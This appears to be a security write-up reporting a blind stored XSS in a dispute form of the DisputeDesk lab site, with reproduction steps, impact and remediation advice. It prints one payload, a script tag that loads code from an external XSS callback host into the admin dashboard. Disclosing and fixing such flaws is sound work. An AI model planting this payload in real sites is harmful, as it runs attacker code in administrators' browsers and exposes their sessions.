## Title
Potential Blind Stored XSS in DisputeDesk Dispute Resolution

## Description
**Affected URL:** https://disputedesk.pwnedbox.site/

DisputeDesk stores user-supplied information from the dispute submission form and displays it in the administrative dashboard. The affected input fields include Name, Phone, Company / merchant, Transaction reference, What happened, Desired resolution, and Evidence summary.

The supplied test description reports an external XSS callback associated with the stored dispute. This suggests that submitted content may be rendered without appropriate output encoding in the administrative interface. Independent verification is required to confirm execution.

## Steps to Reproduce

1. Navigate to https://disputedesk.pwnedbox.site/file.php.
2. Submit a test dispute containing a harmless XSS proof-of-execution marker in the relevant fields.
3. Record the case reference generated after submission.
4. Open https://disputedesk.pwnedbox.site/admin/login.php and sign in using an authorized lab account.
5. Locate the submitted dispute in the administrative dashboard.
6. Check how the stored input is rendered and verify whether JavaScript execution occurs in the authorized test environment.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

**Screenshot 1: Payload input in form.**

<img width="958" height="505" alt="image" src="https://github.com/user-attachments/assets/bee8fa2d-6bc6-447e-954f-04a46e61b504" />
<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/a9150838-36b7-4cb0-a916-46a4a1403dfe" />

**Screenshot 3: Successful dispute registration with the assigned case reference.**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/746fed27-4eb1-4a7e-803b-ad78e33bbcbc" />

**Screenshot 4: DisputeDesk administrative authentication page.**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/3c70b373-a8f8-493d-9845-4bc04a0266f2" />

**Screenshot 5: Stored claimant information displayed in the administrative dashboard.**

<img width="959" height="506" alt="image" src="https://github.com/user-attachments/assets/c31a5449-2c3d-459b-8aaf-422a34db1009" />

**Screenshot 6: Proof-of-execution activity recorded during authorized testing.**

<img width="959" height="506" alt="image" src="https://github.com/user-attachments/assets/41989942-8175-42d2-ae8c-cfb06148ca24" />


**Screenshot 7: Additional execution evidence associated with the reviewed case.**


## Impact

- Script-accessible information within the administrative interface could be exposed.
- Successful exploitation could allow JavaScript execution within an authenticated administrator's browser context.
- Unauthorized operations may be possible depending on the administrator's permissions and existing application protections.

## Remediation

- Apply context-aware output encoding whenever stored dispute information is rendered. For PHP HTML text contexts, use `htmlspecialchars()` with appropriate flags and UTF-8 encoding.
- Validate all dispute form fields and use an allowlist-based HTML sanitizer where rich text is explicitly supported.
- Prevent executable markup through safe rendering practices rather than relying on blacklists of HTML tags or JavaScript functions.
- Use a restrictive Content Security Policy and consider a web application firewall as additional defensive layers, not substitutes for secure output handling.
